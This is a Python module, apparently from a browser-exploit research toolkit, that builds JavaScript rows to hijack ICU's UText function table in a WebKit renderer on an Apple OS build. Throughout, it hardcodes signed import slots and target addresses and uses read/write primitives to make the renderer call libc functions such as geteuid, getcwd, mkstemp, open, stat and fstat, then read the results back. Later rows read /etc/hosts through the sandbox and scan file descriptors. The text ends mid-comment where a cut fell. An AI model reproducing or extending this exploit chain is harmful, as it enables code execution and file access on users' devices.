#!/usr/bin/env python3
"""sitea.py -- site A (`pFuncs+0x48`) arming + the return-sink rows (24A446).

Site A is `_utext_setNativeIndex`'s `blraaz x8` at 0x18f513f48: it calls the
slot at `pFuncs+0x48` with x0 = &ut and then stores the callee's w0 at
`ut+0x28` (`str w0,[x19,#0x28]` at 0x18f513f4c).  It is the ONLY site in the
rung that sinks a return value into the UText (`_utext_next32`'s site N throws
w0 away behind `cbz`).  Whether it can be armed is the return-channel question.

The arming condition is signed:

    (int32)nativeIndexingLimit < (int32)(index - chunkNativeStart)

Every earlier layout wrote `nativeIndexingLimit = 0x10000` (+0x18 =
0x0001_0000_0000_0000), which is >= any small caller index, so the site always
took the `b.ge` skip and stored `index - chunkNativeStart`.  These rows write a
NEGATIVE NIL (`-2.0`), which arms the call.

**Reaching the site AND the window.**  MEASURED: one next() (SA1) and three
nexts (SA4) both leave `ut+0x28` at its `0x100` plant, with every plant
verified.  The static call graph says why and what is left:

  * `RuleBasedBreakIterator::next()` 0x18f5fb344 passes the *cached* break
    (`ldr x0,[x19,#0x88] ; sxtw x1,w21 ; bl 0x18f513f00`);
  * `BreakCache::populateNear` 0x18f536040 passes its scan start
    (`ldr x8,[x20,#8] ; sxtw x1,w22 ; add x0,x8,#0x88 ; bl 0x18f513f00`);
  * `handleNextInternal` re-syncs only for dictionary characters
    (`cmp w9,#0x36 ; b.hi`).

The last two are the slow-path calls, and the only reason they can miss the
sink is the *window*: `_utext_setNativeIndex` tests `index >= chunkNativeStart`
FIRST (`cmp x1,x8 ; b.lt -> site B`, 0x18f513f18/f1c).  Every layout so far
wrote `chunkNativeStart = 1`, so a call with index 0 -- exactly what a
from-the-start scan passes -- lands in site B, which does not store.  Hence
`start=0` in batch SA6.

Readback design: `ut+0x28` is planted as chunkOffset = 0x100, chunkLength =
INT_MIN+1.  The ways that qword can change are then all distinct:

    of == 0x100    site A never ran in this document
    of == idx-st   site A ran and took the skip branch (NIL >= idx-start)
    of == <other>  site A CALLED and the callee's w0 is in ut+0x28

Batches (one callee per row; fresh WebContent per document):

    SA1  ctl_skip   NIL = 0x10000, ONE next   the control that proved the
                                              cached-step requirement (of=0x100)
    SA4  probe2     NIL = 0x10000, 3 nexts    reachability: of becomes idx-start
         getcwd0    NIL = -2.0,    3 nexts    _getcwd -> ut+0x28 == low32(&ut)
         euid0      NIL = -2.0,    3 nexts    _geteuid -> 501
    SA5  mkst2      NIL = -2.0,    3 nexts    _mkstemp -> fd + "XXXXXX" rewritten
         stat2      NIL = -2.0,    3 nexts    _stat64  -> 0xffffffff (EFAULT)

No cache address is typed here except the two slot facts that have no
offsets.json entry (`_geteuid`, `_getcwd`); everything else comes from
`offsets.resolve()`.
"""
from __future__ import annotations

import sys
from pathlib import Path

_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)
import emit     # noqa: E402
import offsets  # noqa: E402
import prims    # noqa: E402
import marker   # noqa: E402   # RC4 reuses the proven stat64 marker rows

# _geteuid: `mov x16,#0x19 ; svc #0x80 ; ret` at 0x237efeb18 (libsystem_kernel,
# symbol in the 24A446 cache's own symtab).  Slot 0x1e84fc4a0 is libsqlite3's
# __AUTH import table (same table as the proven _stat64 slot 0x1e84fc308):
# on-disk qword 0x8020_0000_b7efeb18 = authR key 0 div 0 ad 0 -> target
# 0x237efeb18 (RESEARCH.md; MEASURED).
_GETEUID_SLOT = 0x1E84FC4A0
_GETEUID_TARGET = 0x237EFEB18

# _getcwd(buf, size) at 0x187f16f94 (libsystem_c): x0 = &ut is a writable
# buffer and x1 = the caller's index is the size, so an armed call both returns
# `&ut` (a pointer we already know) and rewrites ut+0x00 with the cwd.  Slot
# 0x1e84fc2f0 is the same libsqlite3 __AUTH table as the proven _stat64 slot
# (hits.txt: `authR 1e84fc2f0 t 187f16f94 key 0 div 0 ad 0`).
_GETCWD_SLOT = 0x1E84FC2F0
_GETCWD_TARGET = 0x187F16F94

# `it.next()` reaches site A only from the *cached* step of
# `RuleBasedBreakIterator::next()` (0x18f5fb344); the first next() is the slow
# path.  Three nexts give the cache at least two cached steps.
TRIGGER_A = "it.next();it.next();it.next();"

# RC4's stat rows: _stat64("/etc/hosts", B) -- READ-ONLY, no _open involved.
# /etc/hosts is explicitly read-allowed in the WebContent sandbox profile
# (`allow file-read*` literal "/private/etc/hosts", RESEARCH.md §4.4.3 Q3) and
# exists before and after, so CH=1 with REAL mode/size/birth/mtime is the
# expected verdict on BOTH rows (Q4 D2); CH=0 now means the stat call shape
# itself failed, not "file absent".  The _open row keeps /tmp/afr:
# /etc/hosts is never opened (never opened for write, never truncated).
RC4_STAT_PATH = "/etc/hosts"

# --- FD: site A `_open` on a file we stage: 10 bytes + NUL in the 16-byte
# UText header (the renderer can read+write /tmp, proven by the RT batch).
# UText magic qword -- the one invariant the fd row breaks on purpose.
FD_PATH = b"/tmp/ncfd1"
# the 8 marker bytes the round-trip writes ("WRCK-7FA", little-endian qword)
FD_MARK = 0x5743524B2D374641


def _add(table, symbol, slot, target, why):
    """Register a slot the distilled offsets.json does not carry yet.

    The two constants below are Lemon/24A446 measurements (the site-A callee and
    the getcwd slot).  They were registered unconditionally, which is how a
    24A437 or A20 table would have silently inherited a 24A446 address and
    `blraaz`-ed a foreign callee.  A value that is not MEASURED *for this
    table's own build* is never pasted in: the row refuses instead, and the
    row for 24A437 `_geteuid` lives in offsets.json (measured-extra.json
    `symbol_rows`) where `resolve()` can see it.
    """
    if symbol in table:
        return
    if table.key != "vPhone Lemon|24A446":
        raise offsets.OffsetError(
            "%s: %s is not measured for %s -- add it to offsets.json "
            "(tools/measured-extra.json symbol_rows), never paste Lemon's "
            "0x%x/0x%x into another build" % (table.key, symbol, table.key,
                                              slot, target))
    table[symbol] = slot
    table.targets[symbol] = target
    table.provenance[symbol] = why
    table.labels[symbol] = "MEASURED"


def sink_report():
    """The readback that decides the row: the sink, the NIL, and the side effects."""
    return [
        ("of", "g32(R(u+0x28n),0)"),
        ("ofq", "gq(R(u+0x28n))"),
        ("nil", "g32(R(u+0x18n),32)"),
        ("st", "g16(R(B),32)"),
        ("sz", "gq(R(B+0x60n))"),
        ("ino", "gq(R(B+8n))"),
        ("hdr", "asc(R(u))+asc(R(u+8n))"),
    ]


def ptr_report():
    """sink_report plus `ofu`: 1 iff the sink equals the low 32 bits of &ut.

    `_getcwd` returns its `buf` argument, i.e. &ut, so `ofu == 1` is a
    return-channel proof that does not depend on the euid value or on any
    kernel side effect.
    """
    return sink_report() + [
        ("ofu", "((R(u+0x28n)&0xffffffffn)===(u&0xffffffffn))?1:0"),
    ]


def build(table, nonce: str = "000000", run: str = "lc2"):
    """-> ({tag: js}, [(batch, [tag, ...]), ...])"""
    if not table.has("_geteuid"):
        _add(table, "_geteuid", _GETEUID_SLOT, _GETEUID_TARGET,
             "libsqlite3 __AUTH import slot, authR key0/div0/ad0 "
             "(RESEARCH.md)")
    HAVE_CWD = table.has("_getcwd")
    if not HAVE_CWD and table.key == "vPhone Lemon|24A446":
        _add(table, "_getcwd", _GETCWD_SLOT, _GETCWD_TARGET,
             "libsqlite3 __AUTH import slot, authR key0/div0/ad0 (hits.txt)")
        HAVE_CWD = True
    nc = emit.page_bound(table)
    rows = {}
    rep = sink_report()

    # ---- SA1: the single-next control (MEASURED: of stays at the plant) ----
    rows["ctl_skip"] = emit.row(
        "ctl_skip",
        nc.site_a("_geteuid", b"/etc/hosts", emit.BUF, nil=prims.NIL),
        table, report=rep, btag=run)

    # ---- SA4: reachability + two independent return sinks -----------------
    rows["probe2"] = emit.row(
        "probe2",
        nc.site_a("_geteuid", b"/etc/hosts", emit.BUF, nil=prims.NIL),
        table, report=rep, btag=run, trigger=TRIGGER_A)
    if HAVE_CWD:
        rows["getcwd0"] = emit.row(
            "getcwd0",
            nc.site_a("_getcwd", b"/etc/hosts", emit.BUF, nil=prims.UT_NIL_ARM),
            table, report=ptr_report(), btag=run, trigger=TRIGGER_A)
    else:
        # `_getcwd` has no measured row for this build: the batch keeps its
        # shape with a read-only probe instead of planting a foreign slot.
        rows["getcwd0"] = emit.row_probe("getcwd0", btag=run)
    rows["euid0"] = emit.row(
        "euid0",
        nc.site_a("_geteuid", b"/etc/hosts", emit.BUF, nil=prims.UT_NIL_ARM),
        table, report=rep, btag=run, trigger=TRIGGER_A)

    # ---- SA6: chunkNativeStart = 0, the index the scan actually passes ----
    rows["probe3"] = emit.row(
        "probe3",
        nc.site_a("_geteuid", b"/etc/hosts", emit.BUF, nil=prims.NIL,
                  start=0),
        table, report=rep, btag=run, trigger=TRIGGER_A)
    rows["euid3"] = emit.row(
        "euid3",
        nc.site_a("_geteuid", b"/etc/hosts", emit.BUF, nil=prims.UT_NIL_ARM,
                  start=0),
        table, report=rep, btag=run, trigger=TRIGGER_A)
    rows["stat3"] = emit.row(
        "stat3",
        nc.site_a("_stat64", b"/etc/hosts", emit.BUF, nil=prims.UT_NIL_ARM,
                  start=0),
        table, report=rep, btag=run, trigger=TRIGGER_A)
    rows["mkst3"] = emit.row(
        "mkst3",
        nc.site_a("_mkstemp", b"/tmp/XXXXXX", emit.BUF, nil=prims.UT_NIL_ARM,
                  start=0),
        table, report=rep, btag=run, trigger=TRIGGER_A)

    # ---- SA7: a break-rich fake chunk, so the break cache is populated ----
    # Handing the walker a real break cadence ("a! a") makes the RBBI find
    # breaks immediately and populate its cache; the cached step is the
    # setNativeIndex caller.  Site N is aimed at a NONEXISTENT path so its
    # return is nonzero (-1) and `utext_next32` keeps walking instead of taking
    # the `cbz w0` early exit.
    AB = 0x00610020_00210061         # u16 "a! a" repeated
    rows["probe5"] = emit.row(
        "probe5",
        nc.site_a("_geteuid", b"/etc/nope", emit.BUF, nil=prims.NIL, start=0),
        table, report=[("of", "g32(R(u+0x28n),0)")], btag=run,
        trigger=TRIGGER_A, fill=AB)
    if HAVE_CWD:
        rows["cwd5"] = emit.row(
            "cwd5",
            nc.site_a("_getcwd", b"/etc/nope", emit.BUF, nil=prims.UT_NIL_ARM, start=0),
            table, report=[("of", "g32(R(u+0x28n),0)"),
                           ("ofu", "((R(u+0x28n)&0xffffffffn)===(u&0xffffffffn))?1:0"),
                           ("hdr", "asc(R(u))")], btag=run,
            trigger=TRIGGER_A, fill=AB)
    else:
        rows["cwd5"] = emit.row_probe("cwd5", btag=run)
    rows["euid5"] = emit.row(
        "euid5",
        nc.site_a("_geteuid", b"/etc/nope", emit.BUF, nil=prims.UT_NIL_ARM, start=0),
        table, report=[("of", "g32(R(u+0x28n),0)")], btag=run,
        trigger=TRIGGER_A, fill=AB)

    # ---- SA8: is pFuncs+0x18 (nativeLength) on the walker's path? ---------
    # ICU's RuleBasedBreakIterator calls utext_nativeLength early, so a valid
    # callee there lets it size the text and reach the cached step; a poison
    # pointer there kills the renderer iff the slot is called at all.
    if HAVE_CWD:
        rows["nl_ok"] = emit.row(
            "nl_ok",
            nc.site_a("_getcwd", b"/etc/nope", emit.BUF, nil=prims.UT_NIL_ARM,
                      start=0, native_length="_geteuid"),
            table, report=[("of", "g32(R(u+0x28n),0)"),
                           ("ofu", "((R(u+0x28n)&0xffffffffn)===(u&0xffffffffn))?1:0"),
                           ("hdr", "asc(R(u))")], btag=run,
            trigger=TRIGGER_A, fill=0x00610020_00210061)
    else:
        rows["nl_ok"] = emit.row_probe("nl_ok", btag=run)
    if HAVE_CWD:
        rows["nl_poison"] = emit.row(
            "nl_poison",
            nc.site_a("_getcwd", b"/etc/nope", emit.BUF, nil=prims.UT_NIL_ARM,
                      start=0, native_length=0x0000414141414141),
            table, report=[("of", "g32(R(u+0x28n),0)")], btag=run,
            trigger=TRIGGER_A, fill=0x00610020_00210061)
    else:
        rows["nl_poison"] = emit.row_probe("nl_poison", btag=run)

    # ---- SA10: the decisive plant-offset discriminator --------------------
    # `ut+0x28` ends at 0x11c/0x11d with a 0x100 plant.  Two readings fit:
    # (i) 0x100 + 28/29 site-N-driven chunkOffset++ steps (no store at all), or
    # (ii) a site-A SKIP store of `index - chunkNativeStart` = 284/285.
    # Moving the plant to 0x2000 separates them: an increment model predicts
    # ~0x201c, a store model predicts 0x11c again.
    C2 = 0x8000000100002000
    rows["pl2"] = emit.row(
        "pl2",
        nc.site_a("_geteuid", b"/etc/nope", emit.BUF, nil=prims.NIL, start=0,
                  chunk=C2),
        table, report=[("of", "g32(R(u+0x28n),0)")], btag=run,
        trigger=TRIGGER_A, fill=0x00610020_00210061)
    rows["pl3"] = emit.row(
        "pl3",
        nc.site_a("_geteuid", b"/etc/nope", emit.BUF, nil=prims.UT_NIL_ARM,
                  start=0, chunk=C2),
        table, report=[("of", "g32(R(u+0x28n),0)")], btag=run,
        trigger=TRIGGER_A, fill=0x00610020_00210061)

    # ---- SA11: the side-effect discriminator -----------------------------
    # `_geteuid` may legitimately return 0 (a root renderer), which makes its
    # sink value ambiguous with "no store at all".  `_mkstemp` cannot be
    # ambiguous: it rewrites "XXXXXX" inside the ut header we own and creates a
    # host-visible file, whatever it returns.  Same layout as SA7.
    rows["dif_m"] = emit.row(
        "dif_m",
        nc.site_a("_mkstemp", b"/tmp/XXXXXX", emit.BUF, nil=prims.UT_NIL_ARM,
                  start=0),
        table, report=[("of", "g32(R(u+0x28n),0)"),
                       ("hdr", "asc(R(u))+asc(R(u+8n))")], btag=run,
        trigger=TRIGGER_A, fill=0x00610020_00210061)

    # ---- SA5: a host-visible side effect and a second callee --------------
    rows["mkst2"] = emit.row(
        "mkst2",
        nc.site_a("_mkstemp", b"/tmp/XXXXXX", emit.BUF, nil=prims.UT_NIL_ARM),
        table, report=rep, btag=run, trigger=TRIGGER_A)
    rows["stat2"] = emit.row(
        "stat2",
        nc.site_a("_stat64", b"/etc/hosts", emit.BUF, nil=prims.UT_NIL_ARM),
        table, report=rep, btag=run, trigger=TRIGGER_A)

    # ---- CA: the segments.containing(0) trigger (RESEARCH.md) ----------
    # The only JS edge that makes ICU call utext_setNativeIndex on the *same*
    # UText `segment()` built: containing(0) -> ubrk_preceding(1) and
    # ubrk_following(0) -> RuleBasedBreakIterator::preceding/following ->
    # `ldr x0,[bi,#0x88] ; bl utext_setNativeIndex(x0, idx)` -> site A.
    # The plant is minimal (NIL, pFuncs, callee + the three live pf copies), so
    # chunkNativeLimit/Start/Contents and `a` stay the real one-text values.
    # Readback: ut+0x28 = 0x1f5 (501, _geteuid) is a value no skip path can
    # produce (0 / 1) and no plant can either (0x100).
    rows["ca_e"] = emit.row_containing(
        "ca_e", nc.contains_a("_geteuid"), table, btag=run,
        map_offset="native_length")

    # Cross-check with a second callee, in the same document: _mkstemp's
    # `XXXXXX` rewrite is a side effect in ut+0x00 and a new file, and its
    # return is an fd (or -1 on the second call, the template being consumed).
    rows["ca_m"] = emit.row_containing(
        "ca_m", nc.contains_a("_mkstemp"), table, path=b"/tmp/XXXXXX", btag=run,
        map_offset="native_length", ctrl=False)

    # ---- CB: same rows, but `mapOffsetToNative` = the callee -------------
    # `preceding` runs `utext_getNativeIndex` after the site; with NIL negative
    # that always takes the `offset > NIL` branch (0x18f53643c) and calls
    # `pf+0x40`.  Pointing that slot at the callee makes the call return the
    # sunk value, so the tail's re-seek lands on the same in-window index and
    # site A sinks it again -- no walk, no provider access, no wash-out.
    rows["cb_e"] = emit.row_containing(
        "cb_e", nc.contains_a("_geteuid"), table, btag=run,
        map_offset="callee")
    rows["cb_m"] = emit.row_containing(
        "cb_m", nc.contains_a("_mkstemp"), table, path=b"/tmp/XXXXXX", btag=run,
        map_offset="callee", ctrl=False)

    # ---- CC: the durable sink (first()) next to the containing() trigger ---
    # `containing()` runs `utext_getNativeIndex` + a break walk *after* the
    # sink, so chunkOffset is re-written by the provider's access; the value
    # read back is then a real text offset, not the callee's return.  `first()`
    # (via `segments[Symbol.iterator]()`) is `bl setNativeIndex ; mov w0,#0 ;
    # retab`, so the sink is durable and read from the *clone's* UText.
    rows["cc_c"] = emit.row_containing(
        "cc_c", nc.contains_a("_geteuid"), table, btag=run,
        map_offset="callee", ctrl=False)
    rows["cc_m"] = emit.row_containing(
        "cc_m", nc.contains_a("_mkstemp"), table, path=b"/tmp/XXXXXX", btag=run,
        map_offset="callee", ctrl=False)

    # ---- CE: control -- the same plant/trigger with the *skip* NIL --------
    # NIL = 0x10000 makes site A take `b.ge` (no call).  Everything else is
    # identical, so this row isolates "did the trigger reach setNativeIndex on
    # the UText we planted" from "does the armed site A call survive".
    rows["ce_s"] = emit.row_containing(
        "ce_s", nc.contains_a("_geteuid", nil=prims.NIL), table, btag=run,
        map_offset="native_length", ctrl=False)

    # ---- CF: the armed site A, but with mapOffsetToNative = nativeLength --
    # The only difference from CE is the NIL, so a crash here is site A's
    # `blraaz [Tb+0x48]` itself (or the site-B access it forces afterwards).
    rows["cf_c"] = emit.row_containing(
        "cf_c", nc.contains_a("_geteuid"), table, btag=run,
        map_offset="native_length", ctrl=False)

    # ---- TG: the sized-table re-run (RESEARCH.md) -------------
    # `cmd2` now stages `Tb` over 14 doubles (0x70 = the real `UTextFuncs` size),
    # so `+0x50` (close -> the nativeLength copy) and the three spares
    # `+0x58/+0x60/+0x68` (the real table's zeros) are our memory instead of
    # adjacent heap.  Staged ladder, one document per row:
    #
    #   tg1  stage (a): armed, `+0x40` = the callee, the old chunk soil
    #   tg2  stage (b): `pFuncs = Tb` only -- real NIL, real chunk, no arm
    #   tg3  stage (c): CF -- armed but `+0x40` = nativeLength, old chunk soil
    #   tg4  the chunk fix: armed, `+0x40` = the callee, REAL chunk untouched
    #   tg5  tg4 with `+0x40` = nativeLength (separates the sink from the wash)
    #   tg6  the short-circuit: armed, real chunk, `+0x40` = the real `access`
    #        (its return is 0 for the garbage x1, so the tail's
    #        `cmp w1,[cache+0x18]` skips populateNear and the sink is durable)
    #   tg7  tg6 with the old chunk soil: does `chunkLength = 0` alone kill it?
    rows["tg1"] = emit.row_containing(
        "tg1", nc.contains_a("_geteuid"), table, btag=run,
        map_offset="callee", ctrl=False)
    rows["tg2"] = emit.row_containing(
        "tg2", nc.contains_a("_geteuid", table_only=True), table, btag=run,
        map_offset="callee", ctrl=False)
    rows["tg3"] = emit.row_containing(
        "tg3", nc.contains_a("_geteuid"), table, btag=run,
        map_offset="native_length", ctrl=False)
    rows["tg4"] = emit.row_containing(
        "tg4", nc.contains_a("_geteuid", soil=False), table, btag=run,
        map_offset="callee", ctrl=False)
    rows["tg5"] = emit.row_containing(
        "tg5", nc.contains_a("_geteuid", soil=False), table, btag=run,
        map_offset="native_length", ctrl=False)
    rows["tg6"] = emit.row_containing(
        "tg6", nc.contains_a("_geteuid", soil=False), table, btag=run,
        map_offset="access", ctrl=False,
        extra_pre="il1=g32(R(R(bi+0x148n)+0x18n),0);")
    rows["tg7"] = emit.row_containing(
        "tg7", nc.contains_a("_geteuid"), table, btag=run,
        map_offset="access", ctrl=False,
        extra_pre="il1=g32(R(R(bi+0x148n)+0x18n),0);")
    # tg8: force the tail's `cmp w1,[cache+0x18]` (0x18f535d1c/d20) to match by
    # planting the BreakCache's own cached position to the value the site-A
    # callee returns, so `populateNear` is never entered even if the cache was
    # not already at 0.  This is the last separator: if it dies too, the death
    # is the site-A call itself, not the walk after it.
    rows["tg8"] = emit.row_containing(
        "tg8", nc.contains_a("_geteuid", soil=False), table, btag=run,
        map_offset="callee", ctrl=False,
        extra_pre="r&=V(R(bi+0x148n)+0x18n,0x1f5n);")
    # tg9: tg8 with a callee the campaign has *actually called* through a slot
    # (`_stat64`, site N in 21 rows): if tg8 dies and tg9 lives, the `_geteuid`
    # qword at 0x1e84fc4a0 is the dead part, not the site-A call.  `_stat64(&ut,
    # x1=index)` answers -1 (EFAULT, the "path" is our magic) => 0xffffffff,
    # which is still a callee return and not a skip value.
    rows["tg9"] = emit.row_containing(
        "tg9", nc.contains_a("_stat64", soil=False), table, btag=run,
        map_offset="callee", ctrl=False, pre_beacon=False,
        extra_pre="r&=V(R(bi+0x148n)+0x18n,0xffffffffn);")
    # tg10: tg8 with the readback chunk reduced to `chunkLength = 1`.  The sink
    # is identical, but a walk can no longer step `chunkOffset` by one through
    # `_utext_next32`'s fast path: either `ut+0x28` reads back the callee's exact
    # return (0x1f5) or the provider moved it to the limit (0x258).
    rows["tg10"] = emit.row_containing(
        "tg10", nc.contains_a("_geteuid", chunk=prims.UT_CHUNK_LEN1), table,
        btag=run, map_offset="callee", ctrl=False,
        extra_pre="r&=V(R(bi+0x148n)+0x18n,0x1f5n);")

    # tg11: tg8 fired twice in the same document.  The first `containing(0)`
    # leaves the break cache warm (its `preceding`/`following` walks both ran
    # once); on the second call the tails may short-circuit at their
    # `cmp w1,[cache+0x18]`, which would leave the second sink's 501 in
    # `ut+0x28` instead of the walk's first-step residue (0x1f6).
    rows["tg11"] = emit.row_containing(
        "tg11", nc.contains_a("_geteuid", soil=False), table, btag=run,
        map_offset="callee", ctrl=False, repeat=2,
        extra_pre="r&=V(R(bi+0x148n)+0x18n,0x1f5n);")

    # ---- RC4: the consolidated 4-call demo, ONE document -------------------
    # (1) _stat64("/etc/hosts", BUF sentinel) -- READ-ONLY: the file exists
    #     (read-allowed in the WebContent sandbox), so CH=1 with real
    #     mode/size/birth/mtime is the EXPECTED verdict (RESEARCH.md §4.4.3 Q4 D2).
    # (2) _open("/tmp/afr", O_CREAT|O_WRONLY|O_TRUNC): the marker plant.  Its
    #     reported cnt is chunkOffset -- the walk counter at ut+0x28 -- and
    #     NEVER an fd: site N discards the callee return (RESEARCH.md §4.4.3 Q2).
    # (3) _stat64("/etc/hosts") again: CH=1 again, real times (the file is
    #     untouched by this document; the two stat rows bracket the open).
    # (4) geteuid via the PROVEN return channel (the TG11 recipe, seg.containing
    #     fired TWICE) -> ut+0x28 = 0x1f5 = 501.
    # Both stat rows prove site N + _stat64 + the buffer + the struct layout
    # against a file that certainly exists; the open row is the only writer.
    # NOTE: the geteuid row needs the SIZED cmd2 rung (14-double Tb = 0x70).
    rows["rc4_ls0"] = marker.v3_stat_row("rc4_ls0", nc, table,
                                         RC4_STAT_PATH, run, fill=AB)
    rows["rc4_op"] = emit.row(
        "rc4_op", nc.open_path(marker.V3_PATH.encode(), marker.V3_OPEN), table,
        btag=run, report=[("path", "asc(R(u))+asc(R(u+8n))"),
                          ("cnt", "g32(R(u+0x28n),0)")], fill=AB)
    rows["rc4_ls1"] = marker.v3_stat_row("rc4_ls1", nc, table,
                                         RC4_STAT_PATH, run, fill=AB)
    rows["euid"] = emit.row_containing(
        "euid", nc.contains_a("_geteuid", soil=False), table, btag=run,
        map_offset="callee", ctrl=False, repeat=2,
        # nc114 (RESEARCH.md) / nc116 (RESEARCH.md): on Air the RBBI is
        # MTE-tagged and ~500 GB outside the window, so R(bi+0x148) needs a
        # standing header at bi+0x128..0x148 -- all four are zeroed by the RBBI
        # constructor (libicucore 0x18f5331dc) and pd reads null -> r=0 abort
        # before the trigger (nc112a: euid:2:1:0:...:258:0:n:n:0:n:n:n:0:0::).
        # The seeding walk MUST run BEFORE the plant (extra_body): gqnc115/116
        # wedged synchronously inside this row with the seed AFTER the plant
        # (RESEARCH.md) -- with the fake pFuncs armed, _utext_setNativeIndex
        # stores the 501 stub return into UText+0x28 and BreakCache::
        # populateNear/seek loops on the corrupted cache.  On the real
        # UText/pFuncs the walk is a plain ICU call: it writes +0x13c/+0x140
        # (0x18f535d80-d94), the k=0/k=1 headers the pd read needs, and warms
        # the BreakCache.  il2/hd name pd and the header so the next payload
        # is self-explaining (RESEARCH.md); the pre-tail /euid.p beacon
        # names a tail-walk wedge (mechanism B) if the final verdict never
        # arrives.
        extra_body="try{sg.containing(0);}catch(x){}",
        extra_pre=("var pd=R(bi+0x148n);"
                   "il2=gq(pd);hd=gq(R(bi+0x140n));"
                   "r=pd?r&V(pd+0x18n,0x1f5n):0;"),
        il_mark=True)

    # ---- ID: the identity batch (nc122, RESEARCH.md §4.4.1) ----------------
    # The nc120a euid row VERBATIM, only the callee swapped.  All four cells
    # are DERIVED (RESEARCH.md §4.4.1 Table B), so every row gates its own slot
    # first and aborts {"e":"g0"} before any plant when the cell is wrong --
    # the fail-closed proof.  Expected verdicts (a mobile WebContent): gate=2,
    # ck=1, of=0x1f5, oq=0x258000001f5, nil=c0000000, il1=7, xe=''.
    #   id_e2  the SECOND _geteuid cell (0x271421db0): validates the -0x3ff0
    #          containermanager slab rule with a target the Air already proved
    #          live (501) -- the cheapest whole-slab confirmation.
    #   id_u/id_g/id_eg  _getuid/_getgid/_getegid: 501 expected; a 0 would
    #          mean a root renderer (a real finding, not a row failure).
    def identity_row(tag, symbol):
        return emit.row_containing(
            tag, nc.contains_a(symbol, soil=False), table, btag=run,
            map_offset="callee", ctrl=False, repeat=2,
            extra_body="try{sg.containing(0);}catch(x){}",
            extra_pre=("var pd=R(bi+0x148n);"
                       "il2=gq(pd);hd=gq(R(bi+0x140n));"
                       "r=pd?r&V(pd+0x18n,0x1f5n):0;"),
            il_mark=True)

    rows["id_e2"] = identity_row("id_e2", "_geteuid2")
    rows["id_u"] = identity_row("id_u", "_getuid")
    rows["id_g"] = identity_row("id_g", "_getgid")
    rows["id_eg"] = identity_row("id_eg", "_getegid")

    # ---- HS: the /etc/hosts content read (nc122, RESEARCH.md §4.4.1) -------
    # REDESIGNED after RESEARCH.md (Guava gqsysval001/002 measured
    # the _open burst at 49111/81688 calls -> fd-table exhaustion; hs2's
    # negative lseek is a NaN double that write64Any refuses, so the hs3
    # re-read proof was structurally impossible; only one fd was ever
    # closed):
    #
    #   D1  the BURST LENGTH is set by the fake chunk's fill (the walk reads
    #       chunkContents until a sentence break): the default 0x2e fill
    #       walked ~50-80k characters -> ~50k opens.  hs1/ur1 now pass
    #       fill=AB -- the rc4 rows' "a! " pattern, MEASURED 28 steps on Air
    #       AND Guava (cOff=0x1c) -- and the verdict reports the open burst
    #       count (K[1]) so an Air run books it.
    #   D2  the negative lseek is GONE (a negative qword is a NaN double;
    #       write64Any refuses d!==d, so u+0x10 kept chunkNativeLimit and
    #       every seek moved the fd FORWARD).  The offset-advanced proof is
    #       now the captured bytes themselves: every burst reads k bytes, so
    #       dst i keeps file[cum(K)-1] and the b0 hex pairs DIFFER across
    #       bursts iff the offset really moved (a stuck offset would repeat
    #       one byte).  hs3 is dropped.
    #   D3  EVERY matched descriptor is closed: the scan is a runtime loop
    #       over candidates 3..40 (post -- zero row bytes per candidate),
    #       collecting EVERY fd whose st_ino matches; hs2's post closes each
    #       match (one burst each; the repeats answer EBADF harmlessly).
    #       Only MATCHED fds are ever closed -- a renderer fd we did not
    #       name is never touched.
    #   D4  the open flag is a harmless NONZERO O_CLOEXEC (0x1000000), not
    #       0: the zero-write drop (prims.py 77-79) would leave x1 at
    #       chunkNativeLimit (O_CREAT|O_ASYNC|O_SHLOCK|O_APPEND) and the
    #       "read-only" claim unproven.  O_CLOEXEC changes the access mode
    #       in no way and its nonzero write always lands.
    #   D5  the ino/rdev readbacks use the C ELEMENTS (X.bits), not R(h+..):
    #       the same fake-header class the phase-1 stat fix removed.  C[k]
    #       IS the qword at h+8k.
    #
    # Buffer layout (C[k] = h+8k): path staged at C[64..76] (h+0x200); the
    # stat64 dest at C[144..162] (h+0x480, 0x90 stride); the fstat scan dests
    # at h+0x520+0x90*(j-3) (C[164+18*(j-3)], past the stat struct -- the
    # review's rw-overlap lesson).  Only the STAT buffer's ino/rdev elements
    # are sentinel-prefilled (0x3141314131413141 -- never a real ino): a
    # failed stat writes NOTHING, so a surviving sentinel reads as 'absent'.
    # The scan dests need no sentinel: a FAILED fstat leaves the fill
    # (0x400a000000000000 or the AB pattern), whose bits cannot equal a real
    # ino, so the ino-equality match is safe.
    h_host, t_host = emit.qw(RC4_STAT_PATH)
    HOST_STAGED = "C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_host, t_host)
    SCAN_BASE = 164            # C[164] = h+0x520: the first fstat dest
    SCAN_LAST = 40             # candidates 3..40 (covers a ~38-fd burst)
    ST_SENT = "0x3141314131413141n"
    STAT_SENT = "C[145]=f(%s);C[147]=f(%s);" % (ST_SENT, ST_SENT)
    # (ur1 trims to the cap: the verdict's fields are the contract; the
    # M-count is derivable from the scan and FY4.m reaches the analyst)
    # the scan loop, in post (runtime JS: costs no row bytes per candidate).
    # fstat never blocks (a pipe fd answers, unlike a read); a match is an
    # ino equality with the stat's own ino.  The gate VAR comes from emit's
    # own naming (s for the first gate, s1.. for the rest) -- a hardcoded
    # index here would call the WRONG slot (s2 is _open in this plan).
    # SCAN_INO is the VARIABLE the caller's post declares for its stat inode
    # (hs1 names it `ino`, ur1 `q1`): the loop is parameterized on it, so
    # the two rows cannot drift apart -- the d34d1e5 bug was exactly this
    # loop hardcoding hs1's `ino` while ur1 declared `q1`, a ReferenceError
    # on the first candidate (ur1 died, FY4 was never set, ur2 answered
    # {e:'nox'} forever, and ur1's ~28 open burst leaked -- the fix review's
    # section 1).
    _, hs1v = emit._gates_for(
        ("pivot", "_stat64", "_open", "_fstat64"), table)
    FVAR = hs1v["_fstat64"]
    _, hs1v2 = emit._gates_for(("pivot", "_stat64", "_open", "_fstat64",
                                "_close"), table)

    def scan_loop(ino_var: str, fvar: str | None = None) -> str:
        """The bounded fd scan.  `fvar` is the row's _fstat64 gate var --
        RESEARCH.md §4.4.2 3.1: the shared loop hardcoded hs1's `s3`, so a row
        whose plan carried only 3 symbols (gates s..s2) died with
        `Can't find variable: s3` BEFORE any verdict (Guava F6).  The
        default is hs1's s3; every other row passes its own."""
        fv = fvar or FVAR
        # the element index form: the dest ADDRESS is h+0x520+0x90*(j-3)
        # (= C[164+18*(j-3)]), so the ino element is C[164+18*(j-3)+1].
        # F8 (gqsysval009): the c893172 compaction expressed this as
